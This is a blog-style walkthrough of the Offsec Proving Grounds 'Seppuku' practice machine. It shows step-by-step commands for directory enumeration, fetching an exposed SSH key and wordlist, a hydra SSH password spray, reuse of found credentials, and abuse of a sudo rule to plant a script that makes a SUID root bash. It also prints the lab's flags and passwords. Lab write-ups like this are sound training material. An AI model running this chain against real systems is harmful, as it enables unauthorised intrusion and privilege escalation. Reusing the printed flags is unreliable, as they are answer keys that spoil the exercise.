---
layout: post
title: "Offsec Proving Grounds - Seppuku Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-30
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, hydra, ssh-key, rbash, sudo-abuse]
img: ":2026-11-30-seppuku/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**Seppuku** — Linux · Intermediate Difficulty

Attack surface: hydra, ssh-key, rbash, sudo-abuse, symlink, suid-bash.

**local.txt:** `fe083bedf66aa4149c401e0c3a0275d1`
**proof.txt:** `d6c6c22c4abd825eb152d572d93d707f`

IP: 192.168.196.90
Description: Multi-user privilege escalation chain. Credential discovery via exposed web directories → SSH as seppuku → sudo ln symlink (read-only) → su samurai → SSH key pivot to tanto → create SUID bash via sudo → execute from seppuku to bypass rbash.

**Linux**
find loot

```
find / -name "local.txt" 2>/dev/null
```

```
hostname && whoami && cat /root/proof.txt && ip a
```

local.txt flag: fe083bedf66aa4149c401e0c3a0275d1
proof.txt flag: d6c6c22c4abd825eb152d572d93d707f

## Vulnerabilities

- Exposed web directories on port 7601 (Apache): SSH keys, password lists, shadow/passwd backups
- Weak SSH credential: seppuku:eeyoree (from /secret/password.lst via hydra)
- seppuku sudo: `ln -sf /root/ /tmp/` — creates /tmp/root → /root/ symlink (not exploitable directly due to 700 perms)
- samurai sudo: `(ALL) NOPASSWD: /../../../../../../home/tanto/.cgi_bin/bin /tmp/*` — runs tanto's binary as root
- SSH private key at /keys/private works for tanto user
- rbash on samurai/tanto — PATH readonly, cannot use / in command names
- Bypass: run SUID rootbash from seppuku session (not in rbash restrictions for path execution)

## Findings

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.3 (no anon) |
| 22 | SSH | OpenSSH 7.9p1 Debian |
| 80 | HTTP | nginx 1.14.2 (401 Basic Auth) |
| 139/445 | SMB | Samba 4.9.5 (no readable shares) |
| 7080 | HTTPS | LiteSpeed (default install) |
| 7601 | HTTP | Apache 2.4.38 — exposed directories |
| 8088 | HTTP | LiteSpeed (default install) |

# Recon

```bash
export ip=192.168.196.90
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

## Enumeration

### Port 7601 — Apache directory listing

Key finds:

- `/keys/private` — SSH private key (works for tanto)
- `/keys/private.bak` — same key backup
- `/secret/password.lst` — 93-entry wordlist
- `/secret/passwd.bak` — backup passwd (old, rabbit-hole user no longer exists)
- `/secret/shadow.bak` — backup shadow
- `/w/password.lst` — same wordlist

```bash
feroxbuster -u http://192.168.196.90:7601 -C 403 404 -x php,txt,html -t 20 -q
curl http://192.168.196.90:7601/keys/private -o id_rsa
curl http://192.168.196.90:7601/secret/password.lst -o password.lst
chmod 600 id_rsa
```

## Users & Credentials (any)

| User | Credential | Source |
|------|-----------|--------|
| seppuku | eeyoree | hydra SSH spray with password.lst |
| samurai | 12345685213456!@!@A | /home/seppuku/.passwd |
| tanto | id_rsa SSH key | /keys/private from port 7601 |

## initial foothold

Hydra SSH spray with the exposed password list against the box name as username:

```bash
hydra -l seppuku -P password.lst ssh://192.168.196.90 -t 10
# [22][ssh] seppuku:eeyoree
ssh seppuku@192.168.196.90
```

local.txt: `fe083bedf66aa4149c401e0c3a0275d1`

## privsec

### Chain: seppuku → samurai → tanto → root

**Step 1 — seppuku sudo (ln symlink, limited use):**

```bash
sudo /usr/bin/ln -sf /root/ /tmp/
# Creates /tmp/root → /root/ but /root is 700 — cannot traverse as seppuku
```

**Step 2 — Get samurai credentials from seppuku home:**

```bash
cat /home/seppuku/.passwd
# 12345685213456!@!@A
su samurai  # works with that password
```

**Step 3 — samurai sudo rule:**

```
(ALL) NOPASSWD: /../../../../../../home/tanto/.cgi_bin/bin /tmp/*
```

Runs `/home/tanto/.cgi_bin/bin` as root with a /tmp/* argument. Directory doesn't exist yet — need tanto access to create it.

**Step 4 — SSH as tanto using exposed key:**

```bash
# From samurai session (rbash allows ssh)
cp /home/peri/offsec/lab/seppuku/id_rsa /tmp/id_rsa
chmod 600 /tmp/id_rsa
ssh -i /tmp/id_rsa tanto@localhost
```

**Step 5 — Create the SUID bash payload as tanto (rbash — no redirects, use vi):**

```bash
mkdir -p /home/tanto/.cgi_bin
vi /home/tanto/.cgi_bin/bin
# Content:
# #!/bin/bash
# cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash
chmod +x /home/tanto/.cgi_bin/bin
exit
```

**Step 6 — Trigger as samurai:**

```bash
touch /tmp/x
sudo /../../../../../../home/tanto/.cgi_bin/bin /tmp/x
# rootbash created with SUID at /tmp/rootbash
```

**Step 7 — Execute from seppuku session (rbash on samurai blocks /path execution):**

```bash
# Back in seppuku SSH session
/tmp/rootbash -p
# euid=0(root)
```

## Proof

```
hostname && whoami && cat /root/proof.txt && ip a
```

```
lab-pg-10-debian10-seppuku1-249-146
root
d6c6c22c4abd825eb152d572d93d707f
inet 192.168.196.90/24
```
